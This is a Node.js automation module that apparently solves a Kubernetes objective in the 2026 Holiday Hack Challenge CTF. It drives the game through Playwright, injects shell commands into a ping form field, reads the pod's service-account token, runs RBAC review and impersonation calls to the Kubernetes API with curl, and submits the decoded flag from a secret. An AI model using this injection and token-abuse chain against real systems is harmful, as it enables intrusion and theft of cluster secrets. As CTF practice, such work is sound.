'use strict';

const {createHash}=require('node:crypto');
const {openStoryTerminal}=require('./snackey-solver.cjs');
const GATE_ORIGIN='https://gatexor.2026.holidayhackchallenge.com';
const SA='/var/run/secrets/kubernetes.io/serviceaccount';
const CHALLENGE_HOST=/^kubechall-[a-z0-9]+\.gx\.holidayhackchallenge\.com$/;
const sleep=ms=>new Promise(resolve=>setTimeout(resolve,ms));

async function waitForPanel(gate,{timeoutMs=15000,pollMs=100}={}){
 const deadline=Date.now()+timeoutMs;
 let count=0;
 do{
  count=await gate.locator('#gxor-panel').count();
  if(count===1)return;
  await sleep(pollMs);
 }while(Date.now()<deadline);
 throw Error('KubeChall GateXOR panel is unavailable');
}
async function waitForChallengeForm(page,{timeoutMs=120000,pollMs=500,reloadEveryMs=3000}={}){
 const deadline=Date.now()+timeoutMs;
 let lastReload=Date.now();
 while(Date.now()<deadline){
  const count=await page.locator('select[name="satellite"] option').count().catch(()=>0);
  if(count>=2)return {status:'ready',options:count};
  if(Date.now()-lastReload>=reloadEveryMs){
   lastReload=Date.now();
   await page.reload({waitUntil:'domcontentloaded',timeout:20000}).catch(()=>{});
  }
  await sleep(pollMs);
 }
 throw Error('KubeChall satellite form did not become ready');
}

function shellQuote(value){return `'${String(value).replaceAll("'", "'\\''")}'`;}
function apiJson(output){
 const start=String(output||'').indexOf('{');
 if(start<0)throw Error('Kubernetes API response did not contain JSON');
 const value=JSON.parse(output.slice(start));
 if(!value||typeof value!=='object'||Array.isArray(value))throw Error('Unexpected Kubernetes API response');
 return value;
}
function impersonationTarget(review){
 if(review?.kind!=='SelfSubjectRulesReview'||review.status?.incomplete!==false)throw Error('Kubernetes permissions review was incomplete');
 const rules=review.status.resourceRules||[];
 const candidates=rules.filter(rule=>rule.verbs?.includes('impersonate')&&rule.apiGroups?.includes('')&&rule.resources?.includes('serviceaccounts'))
  .flatMap(rule=>rule.resourceNames||[]).filter(name=>/^[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?$/.test(name));
 if(candidates.length!==1)throw Error('Expected one named Service Account impersonation permission');
 return candidates[0];
}
function flagFromSecrets(list,namespace){
 if(list?.kind!=='SecretList'||!Array.isArray(list.items))throw Error('Impersonated Secrets list was not returned');
 const matches=list.items.filter(item=>item?.metadata?.namespace===namespace&&item?.metadata?.name==='ctf-flag');
 if(matches.length!==1||typeof matches[0].data?.flag!=='string')throw Error('Expected one flag field in the ctf-flag Secret');
 const encoded=matches[0].data.flag;
 if(!/^(?:[A-Za-z0-9+/]{4})*(?:[A-Za-z0-9+/]{2}==|[A-Za-z0-9+/]{3}=)?$/.test(encoded))throw Error('Flag field is not Base64');
 const flag=Buffer.from(encoded,'base64').toString('utf8');
 if(!/^HHC\{[A-Za-z0-9_!@#$%^&*+.-]{4,120}\}$/.test(flag))throw Error('Decoded Secret is not a bounded HHC flag');
 return flag;
}
async function probe(page,satellite){
 if(!CHALLENGE_HOST.test(new URL(page.url()).hostname))throw Error('Unexpected Kubernetes challenge host');
 const result=await page.evaluate(async value=>{
  const form=document.querySelector('form[method="POST"],form[method="post"]');
  if(!form?.querySelector('select[name="satellite"]'))throw Error('Satellite form unavailable');
  const response=await fetch(location.href,{method:'POST',body:new URLSearchParams({satellite:value}),signal:AbortSignal.timeout(12000)});
  const html=await response.text(),parsed=new DOMParser().parseFromString(html,'text/html');
  return {httpStatus:response.status,output:parsed.querySelector('.output')?.textContent?.trim()||''};
 },satellite);
 if(result.httpStatus!==200||!result.output||result.output.length>200000)throw Error('Satellite probe did not return bounded output');
 return result.output;
}
async function challengePage(game,{state,navigate}={}){
 const context=game.context();
 const instances=context.pages().filter(page=>{try{return CHALLENGE_HOST.test(new URL(page.url()).hostname);}catch{return false;}});
 if(instances.length>1)throw Error('Multiple Kubernetes challenge tabs are open');
 if(instances.length===1){
  if(await instances[0].locator('select[name="satellite"]').count()===1){
   await instances[0].bringToFront();
   return {status:'opened',page:instances[0],reused:true};
  }
  await waitForChallengeForm(instances[0],{timeoutMs:120000});
  await instances[0].bringToFront();
  return {status:'opened',page:instances[0],reused:true,recovered:true};
 }
 // The Story terminal is visible before Morcel and Angel have unlocked it.
 // Detect that gate before clicking; otherwise its in-game notice looks like
 // a failed popup and the worker waits for a tab that can never appear.
 if(typeof state==='function'){
  const scene=await state(game);
  if(scene?.progression?.tokens&&!scene.progression.tokens.includes('termK8s_unlocked'))
   return {status:'story-prerequisite-incomplete',gate:'morcel-angel',next:'Complete Morcel Nougat and Angel Candysalt dialogue before opening Kubernetes Introduction'};
 }
 const gates=context.pages().filter(page=>{try{const url=new URL(page.url());return url.origin===GATE_ORIGIN&&url.pathname==='/timey-whimey';}catch{return false;}});
 if(gates.length>1)throw Error('Multiple KubeChall GateXOR tabs are open');
 const launch=gates.length===1?{status:'opened',page:gates[0]}:
  await openStoryTerminal(game,{state,navigate,terminalId:'termK8s',origin:GATE_ORIGIN,timeoutMs:15000});
 if(launch.status!=='opened')return launch;
 const gate=launch.page;
 await waitForPanel(gate);
 let link=gate.locator('a[href*="kubechall-"]');
 if(await link.count()!==1){
  const button=gate.locator('#gxor-launch');
  await button.waitFor({state:'visible',timeout:15000});
  // GateXOR silently discards RESPAWN while its WebSocket is reconnecting.
  await gate.waitForFunction(()=>typeof gxorWs!=='undefined'&&gxorWs?.readyState===WebSocket.OPEN,null,{timeout:20000});
  await gate.waitForFunction(()=>typeof gxorLastStatus!=='undefined'&&gxorLastStatus!==null,null,{timeout:20000});
  const gateStatus=await gate.evaluate(()=>typeof gxorLastStatus==='undefined'?null:gxorLastStatus?.state||null);
  if(!gateStatus||['NOT_RUNNING','STOPPED','FAILED'].includes(gateStatus)){
   if(await button.isDisabled())throw Error('KubeChall launch is disabled');
   await button.click();
  }
  try{await link.waitFor({state:'visible',timeout:300000});}
  catch{throw Error('KubeChall GateXOR did not expose a running instance within five minutes');}
 }
 if(await link.count()!==1)throw Error('Running challenge link was ambiguous');
 const target=await link.evaluate(node=>({href:node.href,target:node.target}));
 if(!CHALLENGE_HOST.test(new URL(target.href).hostname)||target.target!=='_blank')throw Error('Unexpected challenge link');
 const before=new Set(context.pages());
 await link.click();
 const deadline=Date.now()+15000;
 while(Date.now()<deadline){
  const pages=context.pages().filter(page=>!before.has(page)&&(()=>{try{return CHALLENGE_HOST.test(new URL(page.url()).hostname)}catch{return false}})());
  if(pages.length===1){await pages[0].waitForLoadState('domcontentloaded',{timeout:15000});await pages[0].bringToFront();return {status:'opened',page:pages[0]};}
  if(pages.length>1)throw Error('Multiple challenge tabs opened');
  await new Promise(resolve=>setTimeout(resolve,100));
 }
 return {status:'challenge-tab-unavailable'};
}
async function investigate(page,{record=async()=>{}}={}){
 const options=await page.locator('select[name="satellite"] option').evaluateAll(nodes=>nodes.map(node=>node.value).filter(Boolean));
 if(options.length<2)throw Error('Satellite options unavailable');
 const baseline=await probe(page,options[0]);
 if(!/PING |ping:/.test(baseline))throw Error('Satellite baseline did not reach ping');
 const marker='HHC26_PROBE_'+Math.random().toString(36).slice(2,10);
 const injection=await probe(page,`invalid; echo ${marker}; id; ls ${SA}; cat ${SA}/namespace; echo; printenv KUBERNETES_SERVICE_HOST; printenv KUBERNETES_SERVICE_PORT`);
 const uid=injection.match(/uid=(\d+)\([^)]+\)/)?.[1];
 const namespace=injection.match(/\n([a-z0-9-]+)\n(?:\d{1,3}\.){3}\d{1,3}\n443\s*$/)?.[1];
 const apiHost=injection.match(/\n((?:\d{1,3}\.){3}\d{1,3})\n443\s*$/)?.[1];
 if(!injection.includes(marker)||!uid||!injection.includes('\ntoken\n')||!namespace||!apiHost)throw Error('Shell execution or Kubernetes Service Account evidence missing');
 await record('kubernetes_shell_foothold',{uid:Number(uid),tokenMountObserved:true,namespace,apiHost});
 const api=`https://${apiHost}:443`;
 const token=`TOKEN=$(cat ${SA}/token)`;
 const common=`curl -sS --max-time 6 --cacert ${SA}/ca.crt -H "Authorization: Bearer $TOKEN"`;
 const body=JSON.stringify({apiVersion:'authorization.k8s.io/v1',kind:'SelfSubjectRulesReview',spec:{namespace}});
 const reviewOutput=await probe(page,`invalid; ${token}; ${common} -H 'Content-Type: application/json' -X POST ${api}/apis/authorization.k8s.io/v1/selfsubjectrulesreviews --data ${shellQuote(body)}`);
 const review=apiJson(reviewOutput),name=impersonationTarget(review);
 await record('kubernetes_rbac_review',{complete:true,impersonateServiceAccount:name});
 const listOutput=await probe(page,`invalid; ${token}; ${common} -H "Impersonate-User: system:serviceaccount:${namespace}:${name}" ${api}/api/v1/namespaces/${namespace}/secrets`);
 const list=apiJson(listOutput),flag=flagFromSecrets(list,namespace);
 const evidence={status:'technical-complete',baselineObserved:true,shellMarkerObserved:true,uid:Number(uid),tokenMountObserved:true,apiReviewComplete:true,impersonationTarget:name,secretListObserved:true,secretCount:list.items.length,flagFormatVerified:true,flagSha256:createHash('sha256').update(flag).digest('hex'),namespace};
 await record('kubernetes_secret_recovered',evidence);
 return {...evidence,flag};
}
async function submitStoryFlag(game,flag,{rehearsal=false}={}){
 if(!/^HHC\{[A-Za-z0-9_!@#$%^&*+.-]{4,120}\}$/.test(flag))throw Error('Invalid derived flag');
 await game.goto('https://2026.holidayhackchallenge.com/badge?section=objective&id=objK8s',{waitUntil:'domcontentloaded'});
 try{
  const item=game.locator('.badge-item.selected.objective');
  await item.waitFor({state:'attached',timeout:15000});
  if(await item.count()!==1||!await game.locator('.gamemode-normal').count())return {status:'story-badge-unavailable'};
  if(await item.evaluate(node=>node.classList.contains('completed')))return {status:'already-complete',priorCompleted:true};
  if(rehearsal)return {status:'fresh-badge-required',priorCompleted:false};
  const input=item.locator('input[type="text"],textarea'),submit=item.getByRole('button',{name:'Submit',exact:true});
  if(await input.count()!==1||await submit.count()!==1)return {status:'answer-surface-ambiguous'};
  await input.fill(flag);await submit.click();
  try{await game.locator('.badge-item.selected.objective.completed').waitFor({state:'attached',timeout:6000});return {status:'accepted',priorCompleted:false};}
  catch{return {status:'answer-unverified',priorCompleted:false};}
 }finally{
  const exit=game.locator('.badge a[href="/"]').filter({hasText:/^\[Exit\]$/});
  if(await exit.count()===1){
   await exit.click();
   await game.waitForURL(url=>new URL(url).pathname==='/',{timeout:15000}).catch(()=>{});
  }
  await game.locator('.ent.player.me[data-location]').waitFor({state:'attached',timeout:15000});
  if(new URL(game.url()).pathname!=='/')throw Error('Live Story objective page did not return to the game');
 }
}
async function solveKubernetesStory(game,{state,navigate,record=async()=>{},rehearsal=false}={}){
 const opened=await challengePage(game,{state,navigate});
 if(opened.status!=='opened')return opened;
 await waitForChallengeForm(opened.page,{timeoutMs:120000});
 const result=await investigate(opened.page,{record});
 const submission=await submitStoryFlag(game,result.flag,{rehearsal});
 const {flag,...proof}=result;
 return {...proof,submission,priorCompleted:submission.priorCompleted===true,status:submission.status==='accepted'||rehearsal&&submission.status==='already-complete'?'technical-complete':submission.status};
}
module.exports={GATE_ORIGIN,CHALLENGE_HOST,SA,shellQuote,apiJson,impersonationTarget,flagFromSecrets,probe,waitForPanel,waitForChallengeForm,challengePage,investigate,submitStoryFlag,solveKubernetesStory};
